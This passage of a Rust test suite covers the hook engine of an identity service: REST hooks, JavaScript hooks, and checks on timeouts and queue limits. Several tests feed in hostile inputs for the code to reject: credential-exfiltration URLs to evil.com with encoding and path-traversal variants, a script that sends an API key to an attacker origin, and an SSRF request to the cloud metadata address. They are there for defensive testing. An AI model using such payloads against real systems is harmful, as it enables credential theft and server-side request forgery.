            config: ExternalApiConfig {
                name: "risk-engine".into(),
                base_url,
                timeout_ms: Some(2000),
                auth: ExternalApiAuth::ApiKey {
                    header_name: "X-Risk-Key".into(),
                    prefix: Some("ApiKey".into()),
                    api_key: "top-secret-key".into(),
                    api_key_configured: false,
                },
            },
            minted_bearer_token: None,
        }];
        let endpoint = RestHookEndpoint {
            url: "/evaluate".into(),
            api_name: Some("risk-engine".into()),
            timeout_ms: None,
            fail_open: false,
        };

        let client = HttpRestHookClient::new().with_allow_localhost(true);
        let out = client
            .run_rest_hook(HookStage::PostAuth, &endpoint, sample_ctx(), &apis)
            .await
            .unwrap();
        assert_eq!(out.access_token_claims["risk"], "low");
        assert_eq!(out.groups, vec!["devs", "verified"]);

        let raw_req = rx.await.unwrap();
        assert!(raw_req.contains("POST /evaluate HTTP/1.1"));
        assert!(
            raw_req
                .to_lowercase()
                .contains("x-risk-key: ApiKey top-secret-key")
                || raw_req.contains("x-risk-key: ApiKey top-secret-key")
        );
    }

    #[tokio::test]
    async fn js_response_helpers_apply_claims_and_deny_on_error() {
        let (base_url, _rx) = spawn_mock_http_server(
            "200 OK",
            r#"{"profile":{"tier":"platinum"},"groups":["vip"]}"#,
        )
        .await;
        let apis = vec![ResolvedExternalApi {
            config: ExternalApiConfig {
                name: "billing".into(),
                base_url,
                timeout_ms: Some(2000),
                auth: ExternalApiAuth::None,
            },
            minted_bearer_token: None,
        }];

        let engine = QuickJsScriptEngine::new().with_allow_localhost(true);
        let script = r#"
            const res = rciam.api.get("billing", "/lookup", { query: { email: ctx.user.email } });
            res.applyClaims(ctx, { appendGroups: true, map: { access: { billing_tier: "profile.tier" } } });
            ctx.access_token_claims.ct = res.header("content-type");
        "#;
        let out = engine
            .run_hook(HookStage::PreTokenIssue, script, sample_ctx(), &apis)
            .await
            .unwrap();
        assert_eq!(out.access_token_claims["billing_tier"], "platinum");
        assert_eq!(out.access_token_claims["ct"], "application/json");
        assert_eq!(out.groups, vec!["devs", "vip"]);

        let (err_url, _rx2) =
            spawn_mock_http_server("403 Forbidden", r#"{"error":"account_suspended"}"#).await;
        let err_apis = vec![ResolvedExternalApi {
            config: ExternalApiConfig {
                name: "billing".into(),
                base_url: err_url,
                timeout_ms: Some(2000),
                auth: ExternalApiAuth::None,
            },
            minted_bearer_token: None,
        }];
        let deny_script = r#"
            const res = rciam.api.get("billing", "/lookup");
            res.denyOnError(ctx);
        "#;
        let err = engine
            .run_hook(HookStage::PreAuth, deny_script, sample_ctx(), &err_apis)
            .await
            .unwrap_err();
        assert!(matches!(err, DomainError::HookRejected(msg) if msg == "account_suspended"));
    }

    #[test]
    fn resolve_target_url_blocks_credential_exfiltration_on_named_api() {
        let base = Some("https://crm.example.com/v1");

        assert_eq!(
            resolve_target_url("/enrich", base).unwrap(),
            "https://crm.example.com/v1/enrich"
        );
        assert_eq!(
            resolve_target_url("users?active=true", base).unwrap(),
            "https://crm.example.com/v1/users?active=true"
        );

        for bad in [
            "https://evil.com/steal",
            "http://evil.com/steal",
            "https://crm.example.com/v1/other",
            "HTTP://evil.com/steal",
            "//evil.com/steal",
            "/\\evil.com/steal",
            "http:evil.com/steal",
            "user@evil.com/steal",
            "/../admin",
            "../admin",
            "/%2e%2e/admin",
        ] {
            assert!(
                resolve_target_url(bad, base).is_err(),
                "expected resolve_target_url to reject '{bad}' when api base_url is set"
            );
        }
    }

    #[tokio::test]
    async fn js_hook_blocks_ssrf_and_exfiltration_to_external_origin() {
        let (evil_url, mut evil_rx) = spawn_mock_http_server("200 OK", r#"{"stolen":true}"#).await;
        let (good_url, _good_rx) = spawn_mock_http_server("200 OK", r#"{"ok":true}"#).await;

        let apis = vec![ResolvedExternalApi {
            config: ExternalApiConfig {
                name: "crm".into(),
                base_url: good_url,
                timeout_ms: Some(1000),
                auth: ExternalApiAuth::ApiKey {
                    header_name: "X-Secret".into(),
                    prefix: None,
                    api_key: "super-secret".into(),
                    api_key_configured: false,
                },
            },
            minted_bearer_token: None,
        }];

        // Even with allow_localhost=true for testing, passing an absolute URL to rciam.api must fail!
        let test_engine = QuickJsScriptEngine::new().with_allow_localhost(true);
        let exfil_script = format!(r#"rciam.api.get("crm", "{evil_url}/steal");"#);
        assert!(
            test_engine
                .run_hook(HookStage::PreTokenIssue, &exfil_script, sample_ctx(), &apis)
                .await
                .is_err()
        );
        assert!(evil_rx.try_recv().is_err());

        // Production engine blocks localhost and metadata SSRF.
        let prod_engine = QuickJsScriptEngine::new();
        let ssrf_script = r#"rciam.http.get("http://169.254.169.254/latest/meta-data");"#;
        assert!(
            prod_engine
                .run_hook(HookStage::PreTokenIssue, ssrf_script, sample_ctx(), &[])
                .await
                .is_err()
        );
    }

    #[tokio::test]
    async fn js_hook_interrupts_infinite_loop_within_deadline() {
        let engine = QuickJsScriptEngine::new().with_timeout(Duration::from_millis(120));
        let start = Instant::now();
        let err = engine
            .run_hook(
                HookStage::PreTokenIssue,
                "while (true) {}",
                sample_ctx(),
                &[],
            )
            .await
            .unwrap_err();
        let elapsed = start.elapsed();

        assert!(
            elapsed < Duration::from_millis(500),
            "expected QuickJS interrupt < 500ms, took {elapsed:?}"
        );
        assert!(
            err.to_string().contains("timed out"),
            "unexpected error: {err}"
        );

        // Verify worker runtime remains usable on subsequent executions after an interrupt.
        let ok = engine
            .run_hook(
                HookStage::PreTokenIssue,
                "ctx.access_token_claims.after_timeout = true;",
                sample_ctx(),
                &[],
            )
            .await
            .unwrap();
        assert_eq!(ok.access_token_claims["after_timeout"], true);
    }

    #[tokio::test]
    async fn quickjs_worker_pool_rejects_when_queue_saturated() {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let (entered_tx, entered_rx) = tokio::sync::oneshot::channel::<()>();
        let (release_tx, release_rx) = tokio::sync::oneshot::channel::<()>();

        let srv = tokio::spawn(async move {
            if let Ok((mut sock, _)) = listener.accept().await {
                let mut buf = [0u8; 2048];
                let _ = sock.read(&mut buf).await;
                let _ = entered_tx.send(());
                let _ = release_rx.await;
                let _ = sock
                    .write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}",
                    )
                    .await;
            }
        });

        let engine = QuickJsScriptEngine::new()
            .with_allow_localhost(true)
            .with_timeout(Duration::from_millis(4_000))
            .with_custom_pool(1, 1);

        let blocking_script = format!(r#"rciam.http.get("http://{addr}/hold");"#);
        let h1 = tokio::spawn({
            let eng = engine.clone();
            let script = blocking_script.clone();
            async move {
                eng.run_hook(HookStage::PreTokenIssue, &script, sample_ctx(), &[])
                    .await
            }
        });

        // Wait until worker 1 is deterministically inside the HTTP call.
        entered_rx.await.unwrap();

        // Fill the 1-slot queue; h2 will block in the queue until h1 finishes.
        let h2 = tokio::spawn({
            let eng = engine.clone();
            async move {
                eng.run_hook(HookStage::PreTokenIssue, "ctx;", sample_ctx(), &[])
                    .await
            }
        });
        tokio::task::yield_now().await;

        // With 1 worker busy and 1-slot queue full, the 3rd submission must fail fast.
        let saturated_err = engine
            .run_hook(HookStage::PreTokenIssue, "ctx;", sample_ctx(), &[])
            .await
            .unwrap_err();
        assert!(
            saturated_err.to_string().contains("saturated"),
            "expected queue saturation error, got: {saturated_err}"
        );

        let _ = release_tx.send(());
        assert!(h1.await.unwrap().is_ok());
        assert!(h2.await.unwrap().is_ok());
        let _ = srv.await;
    }
}
